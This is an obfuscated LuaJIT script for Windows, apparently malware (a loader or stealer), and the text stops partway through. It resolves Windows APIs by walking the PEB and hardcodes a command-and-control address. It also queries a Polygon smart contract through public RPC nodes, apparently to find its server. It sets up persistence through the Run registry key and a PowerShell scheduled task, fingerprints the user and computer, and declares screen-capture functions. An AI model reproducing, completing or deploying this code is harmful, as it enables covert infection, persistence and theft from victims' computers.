local O=require("ffi")
local e=require("bit")
local function t(O,t)
    local w= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    local c= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    local P,U={},1
    if#O==0 then
        return O
    end
    for K=1,#O,1 do
        P[K]=e.bxor(string.byte(O,K),string.byte(t,U))
        P[K]=P[K]%1114112
        P[K]=string.format("%02x",P[K])
        U=U+1
        if U>#t then
            U=1
        end
    end
    return table.concat(P,"")
end
local function P(O,t)
    local K= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    local P,U,c={},1,1
    if#t==0 then
        return O
    end
    for O in O:gmatch("%x%x") do
        P[U]=string.char(e.bxor(tonumber(O,16),string.byte(t,c)))
        U=U+1
        c=c+1
        if c>#t then
            c=1
        end
    end
    return table.concat(P,"")
end
local function U(O)
    local t= function(O)
        local e=""
        for t=1,#O/2,1 do
            e=e..O[#O/2+O[t]]
        end
        return e
    end
    local e="ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_"
    return(O:gsub(".", function(O)
        local e,P="",O:byte()
        for O=8,1,-1 do
            e=e..(P%2^O-P%2^(O-1)>-135151- -135151 and "1" or "0")
        end
        return e
    end).."0000"):gsub("%d%d%d?%d?%d?%d?", function(O)
        if#O<6 then
            return ""
        end
        local t=0
        for e=1,(-70511- -357742)-287225,1 do
            t=t+(O:sub(e,e)=="1" and 2^(6-e) or 0)
        end
        return e:sub(t+1,t+1)
    end)..({"";"==";"="})[#O%3+1]
end
local function c(O)
    local P= function(O)
        local e=""
        for t=1,#O/2,1 do
            e=e..O[#O/2+O[t]]
        end
        return e
    end
    local t= function(O)
        local e=""
        for t=1,#O/2,1 do
            e=e..O[#O/2+O[t]]
        end
        return e
    end
    local e="ABCDEFGHIJKLMNOPQRSTUVWXYZabcdefghijklmnopqrstuvwxyz0123456789-_"
    O=string.gsub(O,"[^"..(e.."=]"),"")
    return(O:gsub(".", function(O)
        if O=="=" then
            return ""
        end
        local t,P="",e:find(O)-1
        for O=6,1,(-1669594- -846468)- -823125 do
            t=t..(P%2^O-P%2^(O-1)>0 and "1" or "0")
        end
        return t
    end)):gsub("%d%d%d?%d?%d?%d?%d?%d?", function(O)
        if#O~=-185863- -185871 then
            return ""
        end
        local e=0
        for t=176107-(-428452- -604558),8,1 do
            e=e+(O:sub(t,t)=="1" and 2^(8-t) or 0)
        end
        return string.char(e)
    end)
end
O.cdef("\009typedef const char* pcstr;\n    typedef const wchar_t* pcwstr;\n\009typedef unsigned long ulong;\n    typedef unsigned long long ulonglong;\n\009typedef unsigned char uchar;\n    typedef unsigned short ushort;\n\009typedef unsigned int uint; \n\009typedef int (__stdcall* FARPROC)(); \n    typedef unsigned long (__stdcall* LPTHREAD_START_ROUTINE)(void*);\n\n    static const int SW_HIDE = 0;\n\009\n    typedef struct {\n        ushort e_magic;\n        ushort e_cblp;\n        ushort e_cp;\n        ushort e_crlc;\n        ushort e_cparhdr;\n        ushort e_minalloc;\n        ushort e_maxalloc;\n        ushort e_ss;\n        ushort e_sp;\n        ushort e_csum;\n        ushort e_ip;\n        ushort e_cs;\n        ushort e_lfarlc;\n        ushort e_ovno;\n        ushort e_res[4];\n        ushort e_oemid;\n        ushort e_oeminfo;\n        ushort e_res2[10];\n        long e_lfanew;\n    } IMAGE_DOS_HEADER;\n\n    typedef struct {\n        ulong VirtualAddress;\n        ulong Size;\n    } IMAGE_DATA_DIRECTORY;\n\n    typedef struct {\n        ushort Machine;\n        ushort NumberOfSections;\n        ulong TimeDateStamp;\n        ulong PointerToSymbolTable;\n        ulong NumberOfSymbols;\n        ushort SizeOfOptionalHeader;\n        ushort Characteristics;\n    } IMAGE_FILE_HEADER;\n\n    typedef struct _IMAGE_OPTIONAL_HEADER {\n        ushort Magic;\n        uchar MajorLinkerVersion;\n        uchar MinorLinkerVersion;\n        ulong SizeOfCode;\n        ulong SizeOfInitializedData;\n        ulong SizeOfUninitializedData;\n        ulong AddressOfEntryPoint;\n        ulong BaseOfCode;\n        ulong BaseOfData;\n        ulong ImageBase;\n        ulong SectionAlignment;\n        ulong FileAlignment;\n        ushort MajorOperatingSystemVersion;\n        ushort MinorOperatingSystemVersion;\n        ushort MajorImageVersion;\n        ushort MinorImageVersion;\n        ushort MajorSubsystemVersion;\n        ushort MinorSubsystemVersion;\n        ulong Win32VersionValue;\n        ulong SizeOfImage;\n        ulong SizeOfHeaders;\n        ulong CheckSum;\n        ushort Subsystem;\n        ushort DllCharacteristics;\n        ulong SizeOfStackReserve;\n        ulong SizeOfStackCommit;\n        ulong SizeOfHeapReserve;\n        ulong SizeOfHeapCommit;\n        ulong LoaderFlags;\n        ulong NumberOfRvaAndSizes;\n        IMAGE_DATA_DIRECTORY DataDirectory[16];\n    } IMAGE_OPTIONAL_HEADER32;\n\n    typedef struct {\n        ulong Signature;\n        IMAGE_FILE_HEADER FileHeader;\n        IMAGE_OPTIONAL_HEADER32 OptionalHeader;\n    } IMAGE_NT_HEADERS32;\n\n    typedef struct {\n        ushort Magic;\n        uchar MajorLinkerVersion;\n        uchar MinorLinkerVersion;\n        ulong SizeOfCode;\n        ulong SizeOfInitializedData;\n        ulong SizeOfUninitializedData;\n        ulong AddressOfEntryPoint;\n        ulong BaseOfCode;\n        ulonglong ImageBase;\n        ulong SectionAlignment;\n        ulong FileAlignment;\n        ushort MajorOperatingSystemVersion;\n        ushort MinorOperatingSystemVersion;\n        ushort MajorImageVersion;\n        ushort MinorImageVersion;\n        ushort MajorSubsystemVersion;\n        ushort MinorSubsystemVersion;\n        ulong Win32VersionValue;\n        ulong SizeOfImage;\n        ulong SizeOfHeaders;\n        ulong CheckSum;\n        ushort Subsystem;\n        ushort DllCharacteristics;\n        ulonglong SizeOfStackReserve;\n        ulonglong SizeOfStackCommit;\n        ulonglong SizeOfHeapReserve;\n        ulonglong SizeOfHeapCommit;\n        ulong LoaderFlags;\n        ulong NumberOfRvaAndSizes;\n        IMAGE_DATA_DIRECTORY DataDirectory[16];\n    } IMAGE_OPTIONAL_HEADER64;\n\n    typedef struct {\n        ulong Signature;\n        IMAGE_FILE_HEADER FileHeader;\n        IMAGE_OPTIONAL_HEADER64 OptionalHeader;\n    } IMAGE_NT_HEADERS64;\n\n    typedef struct {\n        ulong Characteristics;\n        ulong TimeDateStamp;\n        ushort MajorVersion;\n        ushort MinorVersion;\n        ulong Name;\n        ulong Base;\n        ulong NumberOfFunctions;\n        ulong NumberOfNames;\n        ulong AddressOfFunctions;    \n        ulong AddressOfNames;         \n        ulong AddressOfNameOrdinals;  \n    } IMAGE_EXPORT_DIRECTORY;\n\n    typedef struct _LIST_ENTRY {\n        struct _LIST_ENTRY *Flink;\n        struct _LIST_ENTRY *Blink;\n    } LIST_ENTRY;\n\n    typedef struct {\n        uchar Reserved1[8];\n        void* Reserved2[3];\n        LIST_ENTRY InMemoryOrderModuleList;\n    } PEB_LDR_DATA;\n\n    typedef struct {\n        uchar Reserved1[2];\n        uchar BeingDebugged;\n        uchar Reserved2[1];\n        void* Reserved3[2];\n        PEB_LDR_DATA* Ldr;\n        void* ProcessParameters;\n        void* Reserved4[3];\n        void* AtlThunkSListPtr;\n        void* Reserved5;\n        ulong Reserved6;\n        void* Reserved7;\n        ulong Reserved8;\n        ulong AtlThunkSListPtr32;\n        void* Reserved9[45];\n        uchar Reserved10[96];\n        void* PostProcessInitRoutine;\n        uchar Reserved11[128];\n        void* Reserved12[1];\n        ulong SessionId;\n    } PEB;\n\n    typedef struct {\n        ushort Length;\n        ushort MaximumLength;\n        wchar_t* Buffer;\n    } UNICODE_STRING;\n\n    typedef struct {\n        LIST_ENTRY InLoadOrderLinks;\n        LIST_ENTRY InMemoryOrderModuleList;\n        LIST_ENTRY InInitializationOrderModuleList;\n        void* DllBase;\n        void* EntryPoint;\n        ulong SizeOfImage;\n        UNICODE_STRING FullDllName;\n        UNICODE_STRING BaseDllName;\n        ulong Flags;\n        ushort LoadCount;\n        ushort TlsIndex;\n        union\n        {\n            LIST_ENTRY HashLinks;\n            struct\n            {\n                void* SectionPointer;\n                ulong CheckSum;\n            };\n        };\n        union\n        {\n            ulong TimeDateStamp;\n            void* LoadedImports;\n        };\n        void* EntryPointActivationContext;\n        void* PatchInformation;\n    } LDR_DATA_TABLE_ENTRY;\n\n\009typedef struct\n\009{\n\009\009int unused;\n\009} *HKEY, *HDC, *HBITMAP;\n\n    typedef struct {\n        ushort bfType;\n        ulong bfSize;\n        ushort bfReserved1;\n        ushort bfReserved2;\n        ulong bfOffBits;\n    } __attribute__((packed)) BITMAPFILEHEADER;\n\n    typedef struct {\n        ulong biSize;\n        long biWidth;\n        long biHeight;\n        ushort biPlanes;\n        ushort biBitCount;\n        ulong biCompression;\n        ulong biSizeImage;\n        long biXPelsPerMeter;\n        long biYPelsPerMeter;\n        ulong biClrUsed;\n        ulong biClrImportant;\n    } BITMAPINFOHEADER;\n\n    typedef struct {\n        long bmType;\n        long bmWidth;\n        long bmHeight;\n        long bmWidthBytes;\n        ushort bmPlanes;\n        ushort bmBitsPixel;\n        void* bmBits;\n    } BITMAP;\n\n    typedef struct {\n        uchar rgbBlue;\n        uchar rgbGreen;\n        uchar rgbRed;\n        uchar rgbReserved;\n    } RGBQUAD;\n\n    typedef struct {\n        BITMAPINFOHEADER bmiHeader;\n        RGBQUAD bmiColors[1];\n    } BITMAPINFO;\n\n    typedef struct {\n        ulong dwOSVersionInfoSize;\n        ulong dwMajorVersion;\n        ulong dwMinorVersion;\n        ulong dwBuildNumber;\n        ulong dwPlatformId;\n        wchar_t szCSDVersion[128];\n        ushort wServicePackMajor;\n        ushort wServicePackMinor;\n        ushort wSuiteMask;\n        uchar wProductType;\n        uchar wReserved;\n    } OSVERSIONINFOEXW;\n\n    typedef struct {\n        ulong TokenIsElevated;\n    } TOKEN_ELEVATION;\n\n    typedef struct {\n        long long QuadPart; \n    } LARGE_INTEGER;\n\n    void* VirtualAlloc(void*, size_t, ulong, ulong);\n    bool VirtualFree(void*, size_t, ulong);\n\n\009bool GetComputerNameW(wchar_t*, ulong*);\n\n    ulong GetLastError();\n    bool CloseHandle(void*);\n\n    void Sleep(int);\n\n    int MultiByteToWideChar(ulong, ulong, pcstr, int, wchar_t*, int); \n    int WideCharToMultiByte(ulong, ulong, pcwstr, int, char*, int, pcstr, int*); \n\n    bool VerifyVersionInfoW(OSVERSIONINFOEXW*, ulong, ulonglong);\n    ulonglong VerSetConditionMask(ulonglong, ulong, uchar);\n\n    void* GetCurrentProcess();\n\n    int GetSystemMetrics(int);\n    HDC GetDC(void*);\n    void* GetCurrentObject(HDC, uint);\n    int GetObjectW(void*, int, void*);\n    bool DeleteObject(void*);\n    HDC CreateCompatibleDC(HDC);\n    HBITMAP CreateDIBSection(HDC, const BITMAPINFO*, uint, void**, void*, ulong);\n    void* SelectObject(HDC, void*);\n    bool BitBlt(HDC, int, int, int, int, HDC, int, int, ulong);\n    bool DeleteDC(HDC);\n    int ReleaseDC(void*, HDC);\n\n    ulong GetTempPathW(ulong, wchar_t*);\n    bool IsWow64Process(void*, bool*);\n    int MessageBoxW(void*, pcwstr, pcwstr, uint);\n\n    void* GetConsoleWindow();\n    int ShowWindow(void*, int);\n\n    int GetFileSizeEx(void*, LARGE_INTEGER*);\n")
local w="nawfy9kpr8xiq2d7vpmaw2kkn8th1fu52iuy09qo688tfp7fo5z8grtp7eerwh6vkohfjc7sq"
local K={"http://89.169.12.191"}
local G="0x1823A9a0Ec8e0C25dD957D0841e3D41a4474bAdc"
local M="0x3bc5de30"
local X={"polygon.drpc.org","polygon.publicnode.com","polygon-mainnet.gateway.tatum.io","polygon-public.nodies.app","rpc-mainnet.matic.quiknode.pro"}
local u={"ip-api.com";"/json/"}
local R="Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/150.0.0.0 Safari/537.36"
local y="845"
local j="517b7c5e5663656a057f"
local Y="ECe6VGLRJum2qYtl79OiOU7aHot7Zhbn"
local Z= nil
local E= nil
local b=1024
local D=string.format("{\n    \"jsonrpc\": \"2.0\",\n    \"method\": \"eth_call\",\n    \"params\": [\n        {\n            \"to\": \"%s\",\n            \"data\": \"%s\"\n        },\n        \"latest\"\n    ],\n    \"id\": 1\n}\n",G,M)
local N={[":"]= true;["-"]= true,["_"]= true,["."]= true,["!"]= true,["~"]= true,["*"]= true,["'"]= true,["("]= true;[")"]= true;["@"]= true,["&"]= true;["="]= true;["$"]= true,[","]= true,[";"]= true}
local function p(e)
    local c= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    local t=O.C["MultiByteToWideChar"](0,0,e,-1, nil,0)
    local P=O.new("wchar_t[?]",t)
    O.C["MultiByteToWideChar"](0,-145432- -145432,e,-1,P,t)
    return P
end
local function I(e)
    local U= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    local t=O.C["WideCharToMultiByte"](0,0,e,-1, nil,-715911- -715911, nil, nil)
    local P=O.new("char[?]",t)
    O.C["WideCharToMultiByte"](0,0,e,-1,P,t, nil, nil)
    return O.string(P)
end
local function v(e)
    local c= function(O)
        local e=""
        for t=1,#O/2,1 do
            e=e..O[#O/2+O[t]]
        end
        return e
    end
    local U= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    local t="-1"
    local P=p(e)
    if P~= nil then
        local e=Z.CreateFileW(P,2147483648,1, nil,-82892- -82895,128, nil)
        if e~=O.cast("void*",-1) then
            local P=O.new("LARGE_INTEGER[1]")
            if O.C["GetFileSizeEx"](e,P)~=0 and P[0]["QuadPart"]>=O.sizeof("IMAGE_DOS_HEADER") then
                local w=tonumber(P[0]["QuadPart"])
                local K=math.min(w,65560)
                local G=Z.CreateFileMappingW(e, nil,2,0,0, nil)
                O.C["CloseHandle"](e)
                if G~= nil then
                    local e=Z.MapViewOfFile(G,4,0,-42315- -42315,tonumber(K))
                    O.C["CloseHandle"](G)
                    if e~= nil then
                        local P=O.cast("uchar*",e)
                        local w=O.cast("IMAGE_DOS_HEADER*",P)
                        if w.e_magic==23117 then
                            local e=tonumber(w.e_lfanew)
                            if e>=0 and e<=K-(O.sizeof("ulong")+O.sizeof("IMAGE_FILE_HEADER")) then
                                local w=O.cast("ulong*",P+e)
                                if w[0]==17744 then
                                    local c=O.cast("IMAGE_FILE_HEADER*",(P+e)+O.sizeof("ulong"))
                                    if c.Machine==332 then
                                        t="x86"
                                    elseif c.Machine==34404 then
                                        t="x64"
                                    end
                                end
                            end
                        end
                        Z.UnmapViewOfFile(e)
                    end
                end
            else
                O.C["CloseHandle"](e)
            end
        end
    end
    return t
end
local function B()
    local P= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    local e=O.new("OSVERSIONINFOEXW[1]")
    e[35518-(((-1704093- -105287)- -854005)- -780319)]={O.sizeof(e[(-1603989- -577128)+1026861]),0;-130184-(-728275- -598091),0;0;{0};0,0;0,1}
    return not O.C["VerifyVersionInfoW"](e,-667782-(-1279609- -611699),O.C["VerSetConditionMask"](0,128,95252+(39684-(-109531+(-572801- -817267)))))
end
local function z(e,t)
    local X= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    local M= function(O)
        local e=""
        for t=1,#O/2,1 do
            e=e..O[#O/2+O[t]]
        end
        return e
    end
    local P=O.cast("IMAGE_DOS_HEADER*",e)
    local U= nil
    if O.arch=="x64" then
        U=O.cast("IMAGE_NT_HEADERS64*",O.cast("uchar*",e)+P.e_lfanew)
    else
        U=O.cast("IMAGE_NT_HEADERS32*",O.cast("uchar*",e)+P.e_lfanew)
    end
    local c=O.cast("IMAGE_EXPORT_DIRECTORY*",O.cast("uchar*",e)+U.OptionalHeader["DataDirectory"][(-1346927- -721397)+625530]["VirtualAddress"])
    local w=O.cast("ulong*",O.cast("uchar*",e)+c.AddressOfFunctions)
    local K=O.cast("ushort*",O.cast("uchar*",e)+c.AddressOfNameOrdinals)
    local G=O.cast("ulong*",O.cast("uchar*",e)+c.AddressOfNames)
    for P=0,c.NumberOfNames-1,1 do
        local U=O.string(O.cast("const char*",O.cast("uchar*",e)+G[P]))
        if U==t then
            return O.cast("FARPROC",O.cast("uchar*",e)+w[K[P]])
        end
    end
end
local function d(e)
    local G= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    local K= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    e=e:lower()
    local t= nil
    if O.arch=="x64" then
        local e=O.C["VirtualAlloc"]( nil,10,12288,64)
        if e~= nil then
            local P=O.new("uchar[10]",101,72,139,4,37,96,-652991- -652991,0,0,195)
            O.copy(e,P,O.sizeof(P))
            local U=O.cast("ulonglong (*)(void)",e)
            t=O.cast("PEB*",U())
            O.C["VirtualFree"](e,0,32768)
        end
    else
        local e=O.C["VirtualAlloc"]( nil,7,-393939- -406227,(-282636- -837238)-(1043373+(144426+(-667959- -34698))))
        if e~= nil then
            local P=O.new("uchar[7]",100,-185551- -185712,48,0,0,0,195)
            O.copy(e,P,O.sizeof(P))
            local U=O.cast("uint (*)(void)",e)
            t=O.cast("PEB*",U())
            O.C["VirtualFree"](e,-66344- -66344,32768)
        end
    end
    local P=t.Ldr
    local U=P.InMemoryOrderModuleList
    local c=U.Flink
    local w=c
    while w~=U do
        local t=O.cast("LDR_DATA_TABLE_ENTRY*",O.cast("uchar*",w)-O.sizeof("LIST_ENTRY"))
        local P=(I(O.cast("wchar_t*",t.FullDllName["Buffer"]))):lower()
        if P:find(e) then
            return O.cast("void*",t.DllBase)
        end
        w=w.Flink
    end
end
local function V(e)
    local M= function(O)
        local e=""
        for t=1,#O/2,1 do
            e=e..O[#O/2+O[t]]
        end
        return e
    end
    local G= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    local t=O.new("UNICODE_STRING[1]")
    local P=O.new("void*[1]")
    local U=d("ntdll.dll")
    local c=O.cast("void (__stdcall*)(UNICODE_STRING*, pcwstr)",z(U,"RtlInitUnicodeString"))
    local w=p(e)
    c(t,w)
    local K=O.cast("long (__stdcall*)(wchar_t*, ulong, UNICODE_STRING*, void**)",z(U,"LdrLoadDll"))
    if K~= nil then
        local O=K( nil,0,t,P)
        return P[-540813- -540813]
    end
end
local function m()
    local M= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    local G= function(O)
        local e=""
        for t=1,#O/2,1 do
            e=e..O[#O/2+O[t]]
        end
        return e
    end
    local e=d("kernel32.dll")
    local t=V("wininet.dll")
    local P=V("shell32.dll")
    local U=V("advapi32.dll")
    local c=V("shlwapi.dll")
    local w=V("winbrand.dll")
    local K={["BrandingFormatString"]=O.cast("wchar_t* (__stdcall*)(pcwstr)",z(w,"BrandingFormatString")),["WinExec"]=O.cast("uint (__stdcall*)(pcstr, uint)",z(e,"WinExec")),["CreateMutexW"]=O.cast("void* (__stdcall*)(void*, bool, pcwstr)",z(e,"CreateMutexW"));["SetFileAttributesW"]=O.cast("bool (__stdcall*)(pcwstr, uint)",z(e,"SetFileAttributesW"));["GetModuleFileNameW"]=O.cast("ulong (__stdcall*)(void*, pcwstr, ulong)",z(e,"GetModuleFileNameW")),["CopyFileW"]=O.cast("bool (__stdcall*)(pcwstr, pcwstr, bool)",z(e,"CopyFileW"));["CreateThread"]=O.cast("void* (__stdcall*)(void*, size_t, LPTHREAD_START_ROUTINE, void*, ulong, ulong*)",z(e,"CreateThread")),["WaitForSingleObject"]=O.cast("uint (__stdcall*)(void*, ulong)",z(e,"WaitForSingleObject")),["VirtualProtect"]=O.cast("bool (__stdcall*)(void*, size_t, ulong, ulong*)",z(e,"VirtualProtect")),["CreateFileW"]=O.cast("void* (__stdcall*)(const wchar_t*, ulong, ulong, void*, ulong, ulong, void*)",z(e,"CreateFileW"));["CreateFileMappingW"]=O.cast("void* (__stdcall*)(void*, void*, ulong, ulong, ulong, const wchar_t*)",z(e,"CreateFileMappingW")),["MapViewOfFile"]=O.cast("void* (__stdcall*)(void*, ulong, ulong, ulong, size_t)",z(e,"MapViewOfFile")),["UnmapViewOfFile"]=O.cast("int (__stdcall*)(const void*)",z(e,"UnmapViewOfFile"));["InternetOpenW"]=O.cast("void* (__stdcall*)(pcwstr, ulong, pcwstr, pcwstr, ulong)",z(t,"InternetOpenW"));["InternetConnectW"]=O.cast("void* (__stdcall*)(void*, pcwstr, ushort, pcwstr, pcwstr, ulong, ulong, ulong)",z(t,"InternetConnectW")),["HttpOpenRequestW"]=O.cast("void* (__stdcall*)(void*, pcwstr, pcwstr, pcwstr, pcwstr, pcwstr*, ulong, ulong)",z(t,"HttpOpenRequestW")),["InternetOpenUrlW"]=O.cast("void* (__stdcall*)(void*, pcwstr, pcwstr, ulong, ulong, ulong)",z(t,"InternetOpenUrlW"));["HttpSendRequestW"]=O.cast("bool (__stdcall*)(void*, pcwstr, ulong, void*, ulong)",z(t,"HttpSendRequestW"));["InternetReadFile"]=O.cast("bool (__stdcall*)(void*, void*, ulong, ulong*)",z(t,"InternetReadFile"));["InternetCloseHandle"]=O.cast("bool (__stdcall*)(void*)",z(t,"InternetCloseHandle"));["HttpQueryInfoW"]=O.cast("bool (__stdcall*)(void*, ulong, void*, ulong*, ulong*)",z(t,"HttpQueryInfoW"));["RegCreateKeyExW"]=O.cast("long (__stdcall*)(HKEY, pcwstr, ulong, wchar_t*, ulong, ulong, const void*, HKEY*, ulong*)",z(U,"RegCreateKeyExW"));["RegSetValueExW"]=O.cast("long (__stdcall*)(HKEY, pcwstr, ulong, ulong, const uchar*, ulong)",z(U,"RegSetValueExW")),["RegCloseKey"]=O.cast("long (__stdcall*)(HKEY)",z(U,"RegCloseKey"));["RegGetValueW"]=O.cast("long (__stdcall*)(HKEY, pcwstr, pcwstr, ulong, ulong*, void*, ulong*)",z(U,"RegGetValueW")),["RegOpenKeyExW"]=O.cast("long (__stdcall*)(HKEY, pcwstr, ulong, ulong, HKEY*)",z(U,"RegOpenKeyExW"));["RegQueryValueExW"]=O.cast("long (__stdcall*)(HKEY, pcwstr, ulong*, ulong*, uchar*, ulong*)",z(U,"RegQueryValueExW"));["OpenProcessToken"]=O.cast("bool (__stdcall*)(void*, ulong, void**)",z(U,"OpenProcessToken"));["GetTokenInformation"]=O.cast("bool (__stdcall*)(void*, ulong, void*, ulong, ulong*)",z(U,"GetTokenInformation")),["CryptAcquireContextW"]=O.cast("bool (__stdcall*)(void**, pcwstr, pcwstr, ulong, ulong)",z(U,"CryptAcquireContextW")),["CryptGenRandom"]=O.cast("bool (__stdcall*)(void*, ulong, uchar*)",z(U,"CryptGenRandom"));["CryptReleaseContext"]=O.cast("bool (__stdcall*)(void*, ulong)",z(U,"CryptReleaseContext"));["GetUserNameW"]=O.cast("bool (__stdcall*)(wchar_t*, ulong*)",z(U,"GetUserNameW")),["SHGetFolderPathW"]=O.cast("long (__stdcall*)(void*, int, void*, ulong, wchar_t*)",z(P,"SHGetFolderPathW"));["SHCreateDirectoryExW"]=O.cast("int (__stdcall*)(void*, pcwstr, void*)",z(P,"SHCreateDirectoryExW")),["PathFileExistsW"]=O.cast("bool (__stdcall*)(pcwstr)",z(c,"PathFileExistsW"))}
    return K
end
local function L(t)
    local U= function(O)
        local e=""
        for t=1,#O/2,1 do
            e=e..O[#O/2+O[t]]
        end
        return e
    end
    t=e.bor(t,32768)
    local P=O.new("wchar_t[?]",b)
    Z.SHGetFolderPathW( nil,t, nil,0,P)
    return I(P).."\\"
end
local function T()
    local e=O.new("wchar_t[?]",b)
    O.C["GetTempPathW"](b,e)
    return I(e)
end
local function s(O)
    local P= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    O=O:gsub("%[","{")
    O=O:gsub("%]","}")
    local e="return "..O:gsub("(\"[^\"]-\")%s*:","[%1]=")
    local t=load(e)
    if t~= nil then
        return t()
    end
end
local function A(O)
    local P= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    local t= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    local e={}
    for O,U in pairs(O) do
        local c=type(U)
        local w
        if c=="table" then
            w=A(U)
        elseif c=="string" then
            w=string.format("%q",U)
        else
            w=tostring(U)
        end
        table.insert(e,string.format("\"%s\":%s",O,w))
    end
    return "{"..(table.concat(e,",").."}")
end
local function f(O)
    local U= function(O)
        local e=""
        for t=1,#O/2,1 do
            e=e..O[#O/2+O[t]]
        end
        return e
    end
    local e={}
    for t=1,#O,2 do
        local P=tonumber(O:sub(t,t+(1003029+(-1822446- -819418))),16)
        table.insert(e,P)
    end
    local t=""
    for O,e in ipairs(e) do
        t=t..string.char(e)
    end
    return t
end
local function S(O)
    local e=O:sub(3)
    local t=e:sub((-132141+-885323)+1017529,128)
    local P=tonumber(t,(-1118730- -131664)+987082)
    local U=e:sub(129,(-382842- -382970)+P*2)
    return f(U)
end
local function q()
    local e= function(O)
        local e=""
        for t=1,#O/2,1 do
            e=e..O[#O/2+O[t]]
        end
        return e
    end
    E=Z.CreateMutexW( nil, false,p(w))
    return O.C["GetLastError"]()==183
end
local function h(O)
    local t= function(O)
        local e=""
        for t=1,#O/2,1 do
            e=e..O[#O/2+O[t]]
        end
        return e
    end
    return Z.PathFileExistsW(p(O))
end
local function g(O,e)
    local t=Z.WinExec(O,e)
    return t
end
local function a(O,e)
    local U= function(O)
        local e=""
        for t=1,#O/2,1 do
            e=e..O[#O/2+O[t]]
        end
        return e
    end
    local t="powershell -Command \"Register-ScheduledTask -TaskName '"..(O..("' -Action (New-ScheduledTaskAction -Execute '"..(e.."') -Trigger (New-ScheduledTaskTrigger -At (Get-Date).AddMinutes(1) -Once) -Settings (New-ScheduledTaskSettingsSet -AllowStartIfOnBatteries -DontStopIfGoingOnBatteries -StartWhenAvailable) -Force\"")))
    return g(t,0)
end
local function i(O,e)
    Z.SetFileAttributesW(p(O),e)
end
local function x(O)
    local e= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    O=O:match("(.*[/\\]).-%..+$") or O
    return Z.SHCreateDirectoryExW( nil,p(O), nil)
end
local function C(O)
    local e=O:find("[/\\][^/\\]*$")
    if e then
        O=O:sub(e+1)
    end
    local t,P=O:match("(.+)(%.[^%.]+)")
    if not t then
        t=O
        P=""
    end
    return{["ext"]=P,["name"]=t}
end
local function l()
    local t= function(O)
        local e=""
        for t=1,#O/2,1 do
            e=e..O[#O/2+O[t]]
        end
        return e
    end
    local e=O.new("wchar_t[?]",b)
    Z.GetModuleFileNameW( nil,e,b)
    e=I(e)
    return{["location"]=e:match("(.*[/\\]).+%..+"),["filepath"]=e}
end
local function J(t,P)
    local K= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    local w= function(O)
        local e=""
        for t=1,#O/2,1 do
            e=e..O[#O/2+O[t]]
        end
        return e
    end
    local U=O.new("HKEY[1]")
    local c=(C(t))["name"] or t
    t="\""..(t.."\"")
    if Z.RegCreateKeyExW(O.cast("HKEY",2147483649),p("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Run"),(-1619132- -978646)+640486, nil,0,e.bor(2,-348775- -348779), nil,U, nil)==0 then
        if P== nil then
            t=p(t)
            Z.RegSetValueExW(U[0],p(c),0,-480580- -480581,O.cast("void*",t),O.sizeof(t))
        else
            P="\""..(P.."\"")
            value=p(t..(" "..P))
            Z.RegSetValueExW(U[0],p(c),0,1,O.cast("void*",value),O.sizeof(value))
        end
        Z.RegCloseKey(U[0])
        if Z.RegCreateKeyExW(O.cast("HKEY",2147483649),p("SOFTWARE\\Microsoft\\Windows\\CurrentVersion\\Explorer\\StartupApproved\\Run"),0, nil,-951869-(-1762500- -810631),e.bor(-443325- -443326,2,4), nil,U, nil)==0 then
            local e=O.new("ulong[1]",12)
            local t=O.new("uchar[?]",e[0],{2})
            local P=O.new("uchar[?]",e[0])
            Z.RegGetValueW(U[0], nil,p(c),8, nil,P,e)
            if t[0]~=P[-484583-(-1047177- -562594)] then
                Z.RegSetValueExW(U[0],p(c),0,3,t,e[(939950+(-2292224- -775025))+577249])
            end
            Z.RegCloseKey(U[0])
        end
    end
end
local function r()
    local U= function(O)
        local e=""
        for t=1,#O/2,1 do
            e=e..O[#O/2+O[t]]
        end
        return e
    end
    local P= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    local e=O.new("ulong[1]",257)
    local t=O.new("wchar_t[?]",e[0])
    Z.GetUserNameW(t,e)
    return I(t)
end
local function H()
    local e=O.new("ulong[1]",32)
    local t=O.new("wchar_t[?]",e[0])
    O.C["GetComputerNameW"](t,e)
    return I(t)
end
local function o()
    local w= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    local c= function(O)
        local e,t=O[#O],""
        for P=1,#e,1 do
            t=t..e[O[P]]
        end
        return t
    end
    local t=O.new("HKEY[1]")
    local P=O.new("wchar_t[?]",37)
    local U=O.new("ulong[1]",O.sizeof(P))
